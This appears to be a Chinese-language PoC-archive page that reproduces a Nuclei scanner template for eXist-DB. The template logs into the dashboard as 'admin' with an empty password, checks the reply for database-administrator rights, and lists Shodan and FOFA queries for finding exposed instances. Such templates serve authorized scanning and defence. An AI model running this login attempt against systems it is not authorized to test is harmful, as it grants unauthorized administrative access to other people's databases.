---
title: 'exist-db-dashboard-access: eXist-DB Dashboard Access'
cve: ''
severity: 高危
type: ''
vendor: ''
product: exist db dashboard access
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/exist-db-dashboard-access.yaml
biupoc_url: https://poc.biu.life/ti/V8ciURj9CvuAkjSqSJJxtGNH2-sB_7-Rngzq8yKbAE4ULDGF9gApiKsB8KRhxsxPZ4RMJP-WpNTwvEwVCthg0Q
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/exist-db-dashboard-access.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://exist-db.org/exist/apps/doc/dashboard
- https://github.com/eXist-db/dashboard
- https://exist-db.org/exist/apps/doc/security
---

# exist-db-dashboard-access: eXist-DB Dashboard Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/V8ciURj9CvuAkjSqSJJxtGNH2-sB_7-Rngzq8yKbAE4ULDGF9gApiKsB8KRhxsxPZ4RMJP-WpNTwvEwVCthg0Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：exist db dashboard access
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

Detects eXist DB dashboard login endpoint access. eXist DB is a document-oriented database that allows you to store and query XML data. The dashboard is a web interface that allows you to manage the database and view the data.

## PoC

```yaml
id: exist-db-dashboard-access

info:
  name: eXist-DB Dashboard Access
  author: ritikchaddha
  severity: high
  description: Detects eXist DB dashboard login endpoint access. eXist DB is a document-oriented database that allows you to store and query XML data. The dashboard is a web interface that allows you to manage the database and view the data.
  reference:
    - https://exist-db.org/
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"eXist db"
    fofa-query: title="eXist db"
  tags: misconfig,exist-db,dashboard,login,exposure,vuln

variables:
  username: "admin"

http:
  - raw:
      - |
        POST /exist/apps/dashboard/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user={{username}}&password=

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - 'user"\s*:\s*"admin"'
          - 'dba"\s*:\s*"true"'
        condition: and

      - type: word
        part: content_type
        words:
          - "application/xml"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206637c04f76e890485dfbe092568ab27ead7bf6a917336fa6d5be850bf5d1bb47022100eb863c9992ee8e9f9d0e952e17b7f15dcff377f1cd9bf1526f9c64590aa03cc7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_exist-db-dashboard-access-exist-db-dashboard-access.yaml`](../../pocs/2026/2026_exist-db-dashboard-access-exist-db-dashboard-access.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/exist-db-dashboard-access.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/exist-db-dashboard-access.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://exist-db.org/exist/apps/doc/dashboard
- https://github.com/eXist-db/dashboard
- https://exist-db.org/exist/apps/doc/security
